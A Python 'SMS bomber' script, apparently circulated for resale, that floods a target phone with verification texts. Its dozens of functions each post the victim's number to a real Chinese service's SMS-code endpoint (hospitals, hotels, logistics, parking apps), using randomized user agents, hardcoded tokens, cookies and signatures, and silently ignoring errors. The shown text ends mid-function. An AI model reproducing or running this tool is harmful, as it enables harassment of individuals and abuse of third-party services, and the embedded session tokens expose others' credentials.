#小无 2改倒卖4000+
#由潜望帮助一部分
#去除水印4000+
import requests
import time
import random
import json
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed

print("小无 @XWQW91")
# ---------- 辅助函数 ----------
def generate_random_user_agent():
    """生成随机User-Agent"""
    ua_list = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
        "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
    ]
    return random.choice(ua_list)

def replace_phone_in_data(data_str, phone):
    """将数据字符串中的占位手机号（如13800000000）替换为实际手机号"""
    # 常见的占位手机号列表，根据实际情况可扩展
    placeholders = ['13800000000', '15915637092', '15915637093', '15915637098', '13800000002', '13856312354', '13000000000']
    for placeholder in placeholders:
        if placeholder in data_str:
            return data_str.replace(placeholder, phone)
    # 如果找不到占位符，直接返回原字符串（可能不需要替换）
    return data_str

def get_current_timestamp():
    """返回当前时间戳字符串（毫秒级或秒级，根据接口需要）"""
    # 默认返回秒级时间戳字符串
    return str(int(time.time()))

# ---------- 所有短信接口函数（按原样保留，只修改缩进和可能的语法错误）----------

def send_sms_2(phone):
    try:
        url = "https://yakeyun.ddsp.go2click.cn/mini/ortho/his/reg/smsApply"
        headers = {
            "Host": "yakeyun.ddsp.go2click.cn",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "appletcode": "mlk",
            "applethid": "",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "logintoken": "24338847b5e0b7f61973a007d7c35a68",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wx7e0a5d8de86658d5/176/page-frame.html"
        }
        data = "{\"phone\":\"13800000000\",\"clientCode\":\"yky2020\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_3(phone):
    try:
        url = "https://ss.duya147.com/zba/api/sms"
        headers = {
            "Host": "ss.duya147.com",
            "Connection": "keep-alive",
            "sec-ch-ua-platform": "\"Android\"",
            "User-Agent": generate_random_user_agent(),
            "Accept": "application/json, text/plain, */*",
            "sec-ch-ua": "\"Not)A;Brand\";v=\"8\", \"Chromium\";v=\"138\", \"Android WebView\";v=\"138\"",
            "Content-Type": "application/json;charset=UTF-8",
            "sec-ch-ua-mobile": "?1",
            "Origin": "https://ss.duya147.com",
            "X-Requested-With": "com.tencent.mobileqq",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Dest": "empty",
            "Referer": "https://ss.duya147.com/abz147/register",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Accept-Language": "zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7"
        }
        data = "{\"mobile\":\"13800000000\",\"flag\":1}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_4(phone):
    try:
        url = "https://api.yahedso.com/notification/codes/login"
        headers = {
            "Host": "api.yahedso.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "channel": "yahe-wechat-mini",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "sassappid": "0",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "token": "eyJhbGciOiJIUzI1NiJ9.eyJsb2dpblRpbWUiOjE3NjU2MTMzMjA3MzAsImxvZ2luVHlwZSI6IldFQ0hBVCIsInVzZXJJZCI6MTk5OTc1MzMyNDA0MzE4MjA5MCwidXNlclNvdXJjZSI6IldFQ0hBVCJ9.eCKWy9UOKnLIj51wc-9oun8QhllP20lU9OT6z676inU",
            "Referer": "https://servicewechat.com/wx28364debdead316c/65/page-frame.html"
        }
        data = "{\"recv\":\"13800000000\",\"verifyValue\":\"111111\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_5(phone):
    try:
        url = "https://mp.dsssp.com/aw_api/v1/login/apiLoginAwService/sendSmsRegisterVerifyCode"
        headers = {
            "Host": "mp.dsssp.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "app-id": "wx10ad116a509bc468",
            "auth": "",
            "shop-id": "0",
            "sign": "338ED133CFFC3C0D330D6C3597B17FE1",
            "User-Agent": generate_random_user_agent(),
            "open-id": "o1tuS5IFsqsYjnB_PQbMhuEjH3UQ",
            "union-id": "ozzMA65SxsPOwTcgv84bXktICFkk",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "v": "1.0.14.34",
            "content-type": "application/json",
            "project-id": "2010156361",
            "store-puid": "82705",
            "ts": get_current_timestamp(),
            "Referer": "https://servicewechat.com/wx10ad116a509bc468/53/page-frame.html"
        }
        data = "{\"mobile\":\"13800000000\",\"areaCode\":\"\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_6(phone):
    try:
        url = "https://m.aldi.com.cn/ouser-web/mobileRegister/sendCaptchasCodeForm.do"
        cookies = {
            "locale": "zh_CN",
            "ut": "",
        }
        headers = {
            "Host": "m.aldi.com.cn",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "p-system": "weChat",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/x-www-form-urlencoded;text/html;charset=utf-8",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "cryptoversion": "621ed7c3d760780a3078f14f",
            "p-releasecode": "",
            "Referer": "https://servicewechat.com/wxcc73ef38a41c951a/373/page-frame.html"
        }
        data = "mobile=13800000000&captchasType=3"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, cookies=cookies, data=data, timeout=5)
    except:
        pass

def send_sms_7(phone):
    try:
        url = f"https://www.ycfwcx.com:12399/GetVcodeAction.do?act=reg&mobilePhone={phone}"
        headers = {
            "Host": "www.ycfwcx.com:12399",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "text/xml;charset=UTF-8",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wx614f5d6294b6da99/41/page-frame.html"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_8(phone):
    try:
        url = "https://www.concare.cn/concare/tms/external/sendSms"
        headers = {
            "Host": "www.concare.cn",
            "Connection": "keep-alive",
            "authorization": "",
            "charset": "utf-8",
            "operatoraccount": "",
            "destination": "192.168.201.129:8045",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "operatorname": "",
            "Referer": "https://servicewechat.com/wx37257d2a7be330e6/240/page-frame.html"
        }
        data = "{\"phone\":\"13800000000\",\"type\":2}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_11(phone):
    try:
        url = f"https://fms.zmd.com.cn/industry/api/applet/driver/getSmsRandomCode?phone={phone}&loginType=1"
        headers = {
            "User-Agent": generate_random_user_agent(),
            "Accept-Encoding": "gzip, deflate, br"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_12(phone):
    try:
        url = f"https://proyiyunliapi.eyunli.com/api/sms/login?phoneNumber={phone}"
        headers = {
            "User-Agent": generate_random_user_agent(),
            "Accept-Encoding": "gzip, deflate, br"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_13(phone):
    try:
        url = "https://scenter.gaojin.com.cn/api/gateway/api/identity/v3/verify-code"
        headers = {
            "Host": "scenter.gaojin.com.cn",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "application-key": "6ad56a704a744a5980f7d8597be59378",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wx8b03134380c41f67/27/page-frame.html"
        }
        data = "{\"type\":1,\"target\":\"13800000000\",\"checkAccount\":true}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_14(phone):
    try:
        url = f"https://tonghang.smartebao.com/oitTrade/applet/sms/sendLoginSms?phoneNo={phone}"
        headers = {
            "Host": "tonghang.smartebao.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "mobile-request": "true",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "token": "",
            "Referer": "https://servicewechat.com/wxcabd5caa3b36fe7d/82/page-frame.html"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_15(phone):
    try:
        url = "https://www.e-zhijian.com/wlhy168/sys/sms"
        headers = {
            "Host": "www.e-zhijian.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "x-access-token": "",
            "Referer": "https://servicewechat.com/wx0165148df5d6b027/18/page-frame.html"
        }
        data = "{\"mobile\":\"13800000000\",\"smsmode\":1,\"randomNumber\":\"\",\"randomKey\":\"13800000000\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_17(phone):
    try:
        url = "https://twebapi.chaojuntms.com/BaseManage/Home/SmsSend"
        headers = {
            "Host": "twebapi.chaojuntms.com",
            "Connection": "keep-alive",
            "authorization": "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJVc2VySWQiOiJBZG1pbiIsIkV4cGlyZSI6IjIwMjAtMTItMDIgMgjvMzM6NTMuOTc5In0.q0p7t0UxzF8clSJudmSkwKO6fHzVCIae4EZ5cDnhYI0",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wxdcc8492fea52479c/23/page-frame.html"
        }
        data = "{\"Moblie\":\"13000000000\",\"SmsCode\":\"\",\"OpenId\":\"\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_18(phone):
    try:
        url = "https://api.cx.chinasinai.com/proxyapi/msg/sendMsg"
        headers = {
            "Host": "api.cx.chinasinai.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/x-www-form-urlencoded",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "token": "",
            "Referer": "https://servicewechat.com/wx456af3c40ce2cb75/222/page-frame.html"
        }
        data = "phone=13800000000"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_19(phone):
    try:
        url = f"https://napi.tudgo.com/logistics/driver/login/captcha?phone={phone}"
        headers = {
            "Host": "napi.tudgo.com",
            "Connection": "keep-alive",
            "authorization": "Bearer",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wxdb81eba0fb33f8e1/24/page-frame.html"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_20(phone):
    try:
        url = f"https://gy.huajichen.com/tms/app/sms/sendAliCode?phone={phone}"
        headers = {
            "User-Agent": generate_random_user_agent(),
            "Accept-Encoding": "gzip, deflate, br"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_22(phone):
    try:
        url = "https://api.ddduo.01tiaodong.cn/proxyapi/msg/sendMsg"
        headers = {
            "Host": "api.ddduo.01tiaodong.cn",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/x-www-form-urlencoded",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "token": "",
            "Referer": "https://servicewechat.com/wx1d8ec8640fe8200e/282/page-frame.html"
        }
        data = "phone=13800000000"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_23(phone):
    try:
        url = "https://prod.java.56etms.com/xq-route-plan-tms/user/sendSmsCodeNoCheck"
        headers = {
            "Host": "prod.java.56etms.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "customer-type": "beta",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/x-www-form-urlencoded",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wx2323bae3a815876d/125/page-frame.html"
        }
        data = "phone=13856312354"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_24(phone):
    try:
        url = "https://yiliuyunshu.cn/wlhyapi/getSmsCode"
        cookies = {
            "SHAREJSESSIONID": "ss-6149fa64-2902-4d25-b3f9-842ce6cae146",
        }
        headers = {
            "Host": "yiliuyunshu.cn",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "product": "app-wlhy-vhc",
            "ip": "111.38.169.240",
            "User-Agent": generate_random_user_agent(),
            "imei": "ss-6149fa64-2902-4d25-b3f9-842ce6cae146",
            "content-type": "application/x-www-form-urlencoded",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "osversion": "wechart-V2403A",
            "Referer": "https://servicewechat.com/wxff5f8ee7ca544929/15/page-frame.html"
        }
        data = "mobile=13800000002&productKey=weapp-wlhy-vhc&session3rd=d6d813d7-e3a4-4052-acd5-3d79bb791350"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, cookies=cookies, data=data, timeout=5)
    except:
        pass

def send_sms_25(phone):
    try:
        url = "https://a.8m18.com/api/driver/login/verification_code"
        headers = {
            "Host": "a.8m18.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "location": "",
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "tocker": "",
            "Referer": "https://servicewechat.com/wx2748049892e9eb92/23/page-frame.html"
        }
        data = "{\"tel\":\"13800000000\",\"pass\":\"\",\"code\":\"\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_26(phone):
    try:
        url = "https://weishop02.huanong1688.com/shop/s/guest/sendRegAuthCode"
        cookies = {
            "HNST_SHOP_USER_INFO_uk1635580563500826624": "",
        }
        headers = {
            "Host": "weishop02.huanong1688.com",
            "Connection": "keep-alive",
            "sec-ch-ua-platform": "\"Android\"",
            "sec-ch-ua": "\"Not)A;Brand\";v=\"8\", \"Chromium\";v=\"138\", \"Android WebView\";v=\"138\"",
            "sec-ch-ua-mobile": "?1",
            "X-Requested-With": "XMLHttpRequest",
            "User-Agent": generate_random_user_agent(),
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/x-www-form-urlencoded;charset=UTF-8",
            "token": "",
            "Origin": "https://weishop02.huanong1688.com",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Dest": "empty",
            "Referer": "https://weishop02.huanong1688.com/uk1635580563500826624/register/index",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Accept-Language": "zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7"
        }
        data = "mobile=13800000000&businessType=1000&tenantId=uk1635580563500826624&lang=zh_CN"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, cookies=cookies, data=data, timeout=5)
    except:
        pass

def send_sms_27(phone):
    try:
        url = f"https://admin.wumazhnmg.com/zmd-service-base/other/getSmsCode?mobile={phone}"
        headers = {
            "User-Agent": generate_random_user_agent(),
            "Accept-Encoding": "gzip, deflate, br"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_28(phone):
    try:
        url = "https://sh.leakeyun.com/weapp/base/sendvalidate"
        headers = {
            "Host": "sh.leakeyun.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "company": "sxthf_TH2024",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wx31a84ba4f865c5ca/5/page-frame.html"
        }
        data = "{\"phone\":\"13800000000\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_30(phone):
    try:
        url = "https://member-purchase.hbxinfadi.com/api/open/member/sms"
        headers = {
            "Host": "member-purchase.hbxinfadi.com",
            "Connection": "keep-alive",
            "authorization": "111",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json; charset=UTF-8",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "app-version": "2.2.4",
            "Referer": "https://servicewechat.com/wx5e1817bd2ac2f220/204/page-frame.html"
        }
        data = "{\"mobile\":\"13800000000\",\"tdc_id\":81,\"PhoneDeviceInfo\":{\"brand\":\"apple\",\"deviceBrand\":\"apple\",\"deviceId\":\"17656331022864097366\",\"deviceModel\":\"V2404A\",\"deviceOrientation\":\"portrait\",\"devicePixelRatio\":3.5,\"model\":\"V2404A\",\"system\":\"Android 14\",\"networkType\":\"wifi\",\"isConnected\":true}}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_32(phone):
    try:
        url = "https://v8mp.600vip.cn/api/GeneralInterface/SendValidationCode"
        headers = {
            "Host": "v8mp.600vip.cn",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "mp_api_shopid": "",
            "content-type": "application/json",
            "mp_api_compcode": "18679393949",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wx165676254d5f5c01/1/page-frame.html"
        }
        data = "{\"Mobile\":\"13800000000\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_34(phone):
    try:
        url = f"https://uc.17win.com/sms/v4/web/verificationCode/send?mobile={phone}&scene=bind&isVoice=N&appId=70774617641171202208031508899"
        headers = {
            "User-Agent": generate_random_user_agent(),
            "Accept-Encoding": "gzip, deflate, br"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_35(phone):
    try:
        url = "https://mcpwxp.motherchildren.com/cloud/ppclient/msg/getauthcode"
        headers = {
            "Host": "mcpwxp.motherchildren.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wx38285c6799dac2d1/284/page-frame.html"
        }
        data = "{\"organCode\":\"HXD2\",\"appCode\":\"HXFYAPP\",\"channelCode\":\"PATIENT_WECHAT_APPLET\",\"phoneNum\":\"13800000000\",\"busiCode\":\"hyt_account\",\"tempCode\":\"normal\",\"clientId\":\"ooo9znbykh\",\"needCheck\":false}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_38(phone):
    try:
        url = f"https://xcx.padtf.com/xcxapi/appuser.php?rec=getsjyzm&phone={phone}&msgtype=4&session_key=33839c2290cc900dab00e8b39cbda6bd"
        headers = {
            "User-Agent": generate_random_user_agent(),
            "Accept-Encoding": "gzip, deflate, br"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_39(phone):
    try:
        url = f"https://www.yida178.cn/prod-api/sendRegisterCode/{phone}"
        headers = {
            "Host": "www.yida178.cn",
            "Connection": "keep-alive",
            "authorization": "Bearer undefined",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "content-language": "zh_CN",
            "Referer": "https://servicewechat.com/wxba8e24dcc66715a4/56/page-frame.html"
        }
        requests.put(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_41(phone):
    try:
        url = "https://www.dxylbzj.com/api/app/sms/code"
        headers = {
            "Host": "www.dxylbzj.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json;charset=utf-8",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wxa1d158d450bd2f57/9/page-frame.html"
        }
        data = "{\"phone\":\"13800000000\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_42(phone):
    try:
        url = "https://cx-hmb.zkydib.com/hmb-js26/api/v1/user/register/sms"
        cookies = {
            "_hmb_cx_sid_js26": "\"js26:wx882ece121b851496:ozRDP6ZsYbD7YPBZAWo19VNkVXmQ\"",
        }
        headers = {
            "Host": "cx-hmb.zkydib.com",
            "Connection": "keep-alive",
            "sec-ch-ua-platform": "\"Android\"",
            "sec-ch-ua": "\"Not)A;Brand\";v=\"8\", \"Chromium\";v=\"138\", \"Android WebView\";v=\"138\"",
            "X-PI-PRO-NUM": "CITY00000022",
            "sec-ch-ua-mobile": "?1",
            "User-Agent": generate_random_user_agent(),
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "projectId": "PJ000059",
            "Origin": "https://cx-hmb.zkydib.com",
            "X-Requested-With": "com.tencent.mobileqq",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Dest": "empty",
            "Referer": "https://cx-hmb.zkydib.com/js26/?t=1765684968808",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Accept-Language": "zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7"
        }
        data = "{\"phoneNo\":\"13800000000\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, cookies=cookies, data=data, timeout=5)
    except:
        pass

def send_sms_43(phone):
    try:
        url = "https://api.hamptonhotels.com.cn/api/User/SendMobileCode"
        headers = {
            "Host": "api.hamptonhotels.com.cn",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "x-auth-header": "a0eemh+SwGEvHHT77TqR0ty9yqUPqYQjeY0wg4TJgOkFjF1ni3mjHxX2Z3dnKlKX9wJ3XViyZlpG423AnsOi/agDcnMElZbdIXqmKVemSQc7119hAzk1pmIoxuyyctlOugOAGN8Ii9ReUGPYTxQh8lTE7aBv2XV5q/ar/E0uFjetT1Y8IMbRWmw/WCp7x/Ad|1|" + get_current_timestamp(),
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wxb9a76c5f2625cfc9/231/page-frame.html"
        }
        data = "{\"reqid\":35,\"mobile\":\"15915637092\",\"no_valid_code\":true}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_44(phone):
    try:
        url = f"https://w.argylehotels.com/hsgroup/api/sms-vcode?phoneNo={phone}&orgId=001"
        headers = {
            "User-Agent": generate_random_user_agent(),
            "Accept-Encoding": "gzip, deflate, br"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_45(phone):
    try:
        url = "https://public.hikparking.com/api/driver/v2/api/sendVerifyCode"
        headers = {
            "Host": "public.hikparking.com",
            "Connection": "keep-alive",
            "authorization": "",
            "clienttype": "8",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wx1db9f853c02f4bd7/60/page-frame.html"
        }
        data = "{\"phone\":\"15915637092\",\"type\":1,\"random\":67,\"sign\":\"21bf8482004d5291ff0c5d04f49561c5\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_46(phone):
    try:
        url = f"https://xtzhtc.cn/acct_security/code/sms?mobile={phone}"
        headers = {
            "Host": "xtzhtc.cn",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "deviceid": "1765704685811908070",
            "Referer": "https://servicewechat.com/wx7f4189124b248255/50/page-frame.html"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_50(phone):
    try:
        url = "https://dlmixc-parking.lncrland.cn/syhgwxh-api/1.0/default/send-msg"
        headers = {
            "Host": "dlmixc-parking.lncrland.cn",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wx61c81e0c74e1c278/13/page-frame.html"
        }
        data = "{\"phone\":\"15915637092\",\"tempType\":\"ZL\",\"channel\":\"MINI\",\"length\":4}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_51(phone):
    try:
        url = f"https://tsms1.sctfia.com/captcha_send?phone={phone}"
        headers = {
            "User-Agent": generate_random_user_agent(),
            "Accept-Encoding": "gzip, deflate, br"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_52(phone):
    try:
        url = "https://php.51jjcx.com/user/Login/sendSMStttt_123"
        headers = {
            "Host": "php.51jjcx.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/x-www-form-urlencoded",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "accept": "application/json, text/plain, */*",
            "Referer": "https://servicewechat.com/wxfaa1ea1ef2c2be3f/231/page-frame.html"
        }
        # 保持原始sign不变，只替换手机号
        data = "phone=15915637092&sign=vepMXAyON4Y2iUmCU8kBK00Wp4jnyWK6WSVlCR86oDLEOYyIM0Z%2FqSwWpTG1hxGB7LVvA8OLZqG9FFOaku2X33spidhBYWG%2B8iwX9%2BottphviMiG2JL%2By6zta3bxGrgYOGu8Nmii6VfiVyoU1clid3F7CLodljKhuuY1IVEbOFxSZ16C%2Fcag%2FOy4UUUlzXvsSwFv4K5%2FFLX5QV3GKhtxqF6aEcUqLJquJPDUNq%2GOZZuaRnb%2B%2Bz9wtJvTk%2BHKnDbIUmNuolvqFTOM%2BV7WS0AvUsSCVgKhHoQsUf7Lz2j0kr1PC1X78mPEn82nz8%2BAl6%2FAFSNHDeoknBTzpnNgmrm5OQ%3D%3D"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_53(phone):
    try:
        url = "https://skyclient.shangshuikeji.cn/h5/v1/passenger/user/wx/sendVerifyCode"
        headers = {
            "Host": "skyclient.shangshuikeji.cn",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json;charset=UTF-8",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "_yy_cid": "100001",
            "Referer": "https://servicewechat.com/wx0f7efcce0dffa575/300/page-frame.html"
        }
        data = "{\"channelId\":\"100001\",\"sdk\":\"3.8.12\",\"deviceModel\":\"V2403A\",\"appversion\":\"release/feat_20251204\",\"pf\":2,\"channel\":\"wechat_applet\",\"openId\":\"o-Fd45UsgFym5ruBA3kcGn_-Hd6c\",\"commonParams\":\"{\\\"sdk\\\":\\\"3.8.12\\\",\\\"deviceModel\\\":\\\"V2403A\\\",\\\"appversion\\\":\\\"release/feat_20251204\\\",\\\"pf\\\":2,\\\"channel\\\":\\\"wechat_applet\\\",\\\"openId\\\":\\\"o-Fd45UsgFym5ruBA3kcGn_-Hd6c\\\"}\",\"mobile\":\"15915637092\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_56(phone):
    try:
        url = f"https://mini.shangyubike.com/USER-SERVICE/sms/sendValidCode?mobileNo={phone}&reqType=Regist"
        headers = {
            "User-Agent": generate_random_user_agent(),
            "Accept-Encoding": "gzip, deflate, br"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_57(phone):
    try:
        url = "https://appdl.zzcyjt.com:60044/api/person/getLoginCode"
        headers = {
            "Host": "appdl.zzcyjt.com:60044",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wxba28c1653b77e510/215/page-frame.html"
        }
        data = "{\"phoneNumber\":\"15915637093\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_58(phone):
    try:
        url = "https://load.dingdatech.com/api/uum/security/getVcode"
        headers = {
            "Host": "load.dingdatech.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wxf7c61a26a092859c/60/page-frame.html"
        }
        data = "{\"appId\":\"mtacf84f3423b0e6132\",\"phoneNO\":\"15915637093\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
